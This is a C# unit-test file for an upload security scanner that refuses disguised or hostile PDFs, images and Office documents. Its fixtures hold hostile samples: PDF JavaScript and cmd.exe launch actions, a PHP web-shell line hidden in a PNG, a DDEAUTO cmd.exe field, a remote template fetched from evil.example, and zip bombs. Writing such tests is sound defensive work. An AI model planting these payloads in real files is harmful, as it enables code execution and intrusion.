using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.FileProviders;
using Microsoft.Extensions.Hosting;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using ATOGRegistration.Infrastructure.Services;
using ATOGRegistration.Infrastructure.Services.Security;
using System.IO.Compression;
using System.Text;

namespace ATOGRegistration.Infrastructure.Tests
{
    /// <summary>Upload security scan, with small hand-made samples of each threat (no real malware).</summary>
    public class FileSecurityScannerTests
    {
        private sealed class FakeAntivirus : IAntivirusScanner
        {
            public AntivirusVerdict Verdict { get; set; } = AntivirusVerdict.NotConfigured;
            public Task<AntivirusVerdict> ScanAsync(byte[] content, CancellationToken cancellationToken = default) => Task.FromResult(Verdict);
        }

        private readonly FakeAntivirus _antivirus = new();
        private readonly FileSecurityOptions _options = new();

        private FileSecurityScanner Scanner() => new(Options.Create(_options), _antivirus, NullLogger<FileSecurityScanner>.Instance);

        private async Task AssertSafeAsync(byte[] content, string name)
        {
            var result = await Scanner().ScanAsync(content, name);
            Assert.True(result.IsSafe, result.Reason);
            Assert.Equal(64, result.Sha256.Length);
        }

        private async Task AssertRefusedAsync(byte[] content, string name, string reasonPart)
        {
            var result = await Scanner().ScanAsync(content, name);
            Assert.False(result.IsSafe);
            Assert.Contains(reasonPart, result.Reason, StringComparison.OrdinalIgnoreCase);
        }

        // ------------------------------------------------------------------ samples

        private static byte[] Ascii(string text) => Encoding.Latin1.GetBytes(text);

        private static byte[] Pdf(string body = "1 0 obj << /Type /Catalog >> endobj") =>
            Ascii($"%PDF-1.4\n{body}\ntrailer << /Root 1 0 R >>\n%%EOF\n");

        private static byte[] PdfWithCompressedObject(string objectText)
        {
            using var compressed = new MemoryStream();
            using (var zlib = new ZLibStream(compressed, CompressionLevel.Optimal, leaveOpen: true))
                zlib.Write(Ascii(objectText));
            var data = compressed.ToArray();
            return Concat(Ascii($"%PDF-1.5\n5 0 obj << /Type /ObjStm /Filter /FlateDecode /Length {data.Length} >>\nstream\n"),
                data, Ascii("\nendstream\nendobj\ntrailer << >>\n%%EOF\n"));
        }

        private static byte[] Png(uint width = 1, uint height = 1, byte[]? beforeEnd = null, byte[]? afterEnd = null)
        {
            var header = new byte[] { 0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A };
            var ihdr = Concat(new byte[] { 0, 0, 0, 13 }, Ascii("IHDR"), BigEndian(width), BigEndian(height),
                new byte[] { 8, 2, 0, 0, 0 }, new byte[4]);
            var iend = Concat(new byte[4], Ascii("IEND"), new byte[4]);
            return Concat(header, ihdr, beforeEnd ?? Array.Empty<byte>(), iend, afterEnd ?? Array.Empty<byte>());
        }

        private static byte[] Jpeg(ushort width = 2, ushort height = 2, byte[]? afterEnd = null) => Concat(
            new byte[] { 0xFF, 0xD8 },
            new byte[] { 0xFF, 0xC0, 0x00, 0x11, 0x08, (byte)(height >> 8), (byte)height, (byte)(width >> 8), (byte)width, 0x03 },
            new byte[9],
            new byte[] { 0xFF, 0xD9 },
            afterEnd ?? Array.Empty<byte>());

        private static byte[] Office(string root, params (string Name, string Content)[] extra)
        {
            using var buffer = new MemoryStream();
            using (var zip = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
            {
                void Add(string name, string content)
                {
                    using var writer = new StreamWriter(zip.CreateEntry(name).Open());
                    writer.Write(content);
                }
                Add("[Content_Types].xml", "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>");
                Add(root == "word" ? "word/document.xml" : "xl/workbook.xml", "<doc/>");
                foreach (var (name, content) in extra)
                    Add(name, content);
            }
            return buffer.ToArray();
        }

        private static byte[] OleWith(string streamName) => Concat(
            new byte[] { 0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1 }, new byte[504], Encoding.Unicode.GetBytes(streamName), new byte[64]);

        private static byte[] BigEndian(uint value) => new[] { (byte)(value >> 24), (byte)(value >> 16), (byte)(value >> 8), (byte)value };

        private static byte[] Concat(params byte[][] parts) => parts.SelectMany(p => p).ToArray();

        // ------------------------------------------------------------------ clean files pass

        [Fact]
        public async Task Clean_files_of_every_allowed_type_pass()
        {
            await AssertSafeAsync(Pdf(), "report.pdf");
            await AssertSafeAsync(Png(), "photo.png");
            await AssertSafeAsync(Jpeg(), "photo.JPG");
            await AssertSafeAsync(Office("word"), "letter.docx");
            await AssertSafeAsync(Office("xl"), "sheet.xlsx");
            await AssertSafeAsync(OleWith("WordDocument"), "old.doc");
            await AssertSafeAsync(Pdf(), "Site visit report (final).v2.pdf");
        }

        // ------------------------------------------------------------------ names, size, type

        [Theory]
        [InlineData("invoice.exe.pdf", "hides another file type")]
        [InlineData("photo.php.pdf", "hides another file type")]
        [InlineData("report\u202Efdp.exe.pdf", "not allowed")]
        [InlineData("CON.pdf", "not valid")]
        [InlineData("report.pdf.", "not valid")]
        [InlineData("re\u0001port.pdf", "not allowed")]
        public async Task Disguised_or_invalid_names_are_refused(string name, string reason) =>
            await AssertRefusedAsync(Pdf(), name, reason);

        [Fact]
        public async Task Type_size_and_content_must_match()
        {
            await AssertRefusedAsync(Ascii("MZ\x90\0 this program"), "setup.exe", "not allowed");
            await AssertRefusedAsync(Png(), "scan.pdf", "does not match");                 // renamed image
            await AssertRefusedAsync(Ascii("<html><script>x</script></html>"), "page.pdf", "does not match");
            await AssertRefusedAsync(Office("word"), "sheet.xlsx", "does not match");      // Word file named .xlsx
            await AssertRefusedAsync(Array.Empty<byte>(), "empty.pdf", "empty");

            _options.MaxFileBytes = 10;
            await AssertRefusedAsync(Pdf(), "big.pdf", "MB or smaller");
        }

        // ------------------------------------------------------------------ PDF

        [Theory]
        [InlineData("1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj")]
        [InlineData("1 0 obj << /OpenAction << /S /Launch /F (cmd.exe) >> >> endobj")]
        [InlineData("1 0 obj << /Names << /EmbeddedFiles 2 0 R >> >> endobj")]
        [InlineData("1 0 obj << /S /J#61vaScript /JS (x) >> endobj")]
        public async Task Pdfs_with_active_content_are_refused(string body) =>
            await AssertRefusedAsync(Pdf(body), "form.pdf", "not allowed");

        [Fact]
        public async Task Active_content_hidden_in_compressed_streams_is_found()
        {
            await AssertRefusedAsync(PdfWithCompressedObject("<< /S /JavaScript /JS (app.alert(1)) >>"), "form.pdf", "not allowed");
            await AssertSafeAsync(PdfWithCompressedObject("<< /Type /Page /MediaBox [0 0 612 792] >>"), "form.pdf");
        }

        [Fact]
        public async Task Incomplete_pdfs_and_pdfs_with_html_are_refused()
        {
            await AssertRefusedAsync(Ascii("%PDF-1.4\n1 0 obj << >> endobj\n"), "cut.pdf", "damaged");
            await AssertRefusedAsync(Pdf("1 0 obj << /Title (<script>alert(1)</script>) >> endobj"), "x.pdf", "hidden script");
        }

        // ------------------------------------------------------------------ images

        [Fact]
        public async Task Images_with_hidden_code_or_appended_files_are_refused()
        {
            await AssertRefusedAsync(Png(beforeEnd: Ascii("tEXt<?php system($_GET['c']); ?>")), "a.png", "hidden script");
            await AssertRefusedAsync(Png(afterEnd: Ascii("PK\x03\x04 a whole zip archive appended here")), "a.png", "extra data");
            await AssertRefusedAsync(Jpeg(afterEnd: new byte[200]), "a.jpg", "extra data");
        }

        [Fact]
        public async Task Decompression_bomb_images_are_refused()
        {
            await AssertRefusedAsync(Png(50_000, 50_000), "huge.png", "too large");
            await AssertRefusedAsync(Jpeg(65_000, 65_000), "huge.jpg", "too large");
        }

        // ------------------------------------------------------------------ Office

        [Fact]
        public async Task Office_files_with_macros_activex_dde_or_remote_templates_are_refused()
        {
            await AssertRefusedAsync(Office("word", ("word/vbaProject.bin", "x")), "a.docx", "macros");
            await AssertRefusedAsync(Office("xl", ("xl/activeX/activeX1.xml", "<x/>")), "a.xlsx", "ActiveX");
            await AssertRefusedAsync(Office("xl", ("xl/externalLinks/externalLink1.xml", "<x/>")), "a.xlsx", "links to other files");
            await AssertRefusedAsync(Office("word", ("word/embeddings/payload.exe", "MZ")), "a.docx", "embedded programs");
            await AssertRefusedAsync(Office("word", ("word/_rels/settings.xml.rels",
                "<Relationships><Relationship Id=\"r1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" " +
                "Target=\"http://evil.example/t.dotm\" TargetMode=\"External\"/></Relationships>")), "a.docx", "from outside");
            await AssertRefusedAsync(Office("word", ("word/footer1.xml",
                "<w:ftr><w:instrText xml:space=\"preserve\"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\"</w:instrText></w:ftr>")), "a.docx", "DDE");
        }

        [Fact]
        public async Task Ordinary_hyperlinks_in_office_files_are_allowed()
        {
            await AssertSafeAsync(Office("word", ("word/_rels/document.xml.rels",
                "<Relationships><Relationship Id=\"r1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" " +
                "Target=\"https://sikkim.gov.in\" TargetMode=\"External\"/></Relationships>")), "a.docx");
        }

        [Fact]
        public async Task Old_office_files_with_macros_or_packages_are_refused()
        {
            await AssertRefusedAsync(OleWith("_VBA_PROJECT"), "a.doc", "macros");
            await AssertRefusedAsync(OleWith("\u0001Ole10Native"), "a.xls", "embedded programs");
        }

        [Fact]
        public async Task Zip_bombs_are_refused()
        {
            _options.MaxUncompressedBytes = 1000;
            await AssertRefusedAsync(Office("word", ("word/big.xml", new string('a', 50_000))), "a.docx", "unsafe size");
        }

        // ------------------------------------------------------------------ antivirus

        [Fact]
        public async Task Antivirus_findings_and_outages_are_honoured()
        {
            _antivirus.Verdict = new AntivirusVerdict(true, true, false, "ClamAV: Eicar-Signature FOUND");
            await AssertRefusedAsync(Pdf(), "a.pdf", "virus scan");

            _antivirus.Verdict = new AntivirusVerdict(false, false, true, "ClamAV unavailable");
            await AssertRefusedAsync(Pdf(), "a.pdf", "could not be checked");

            _options.ClamAv.FailClosed = false;
            await AssertSafeAsync(Pdf(), "a.pdf");
        }

        // ------------------------------------------------------------------ storage

        private sealed class TestEnvironment : IHostEnvironment
        {
            public string EnvironmentName { get; set; } = "Test";
            public string ApplicationName { get; set; } = "Test";
            public string ContentRootPath { get; set; } = string.Empty;
            public IFileProvider ContentRootFileProvider { get; set; } = new NullFileProvider();
        }

        [Fact]
        public async Task File_storage_refuses_unsafe_uploads_before_writing_anything()
        {
            var root = Path.Combine(Path.GetTempPath(), "sdmis-scan-" + Guid.NewGuid().ToString("N"));
            try
            {
                var storage = new FileStorageService(new TestEnvironment { ContentRootPath = root },
                    NullLogger<FileStorageService>.Instance, Scanner());

                var bad = Pdf("1 0 obj << /S /JavaScript /JS (x) >> endobj");
                var badFile = new FormFile(new MemoryStream(bad), 0, bad.Length, "file", "form.pdf");
                var error = await Assert.ThrowsAnyAsync<ArgumentException>(() => storage.SaveFileAsync(badFile, "documents"));
                Assert.Contains("not allowed", error.Message);
                Assert.False(Directory.Exists(Path.Combine(root, "wwwroot", "uploads", "documents"))
                    && Directory.EnumerateFiles(Path.Combine(root, "wwwroot", "uploads", "documents")).Any());

                var good = Pdf();
                var path = await storage.SaveFileAsync(new FormFile(new MemoryStream(good), 0, good.Length, "file", "report.pdf"), "documents");
                Assert.StartsWith("/uploads/documents/", path);
                Assert.True(storage.FileExists(path));

                await Assert.ThrowsAnyAsync<ArgumentException>(() =>
                    storage.SaveBase64FileAsync(Convert.ToBase64String(Png(afterEnd: new byte[100])), "image.png", "forms"));
            }
            finally
            {
                if (Directory.Exists(root))
                    Directory.Delete(root, true);
            }
        }
    }
}
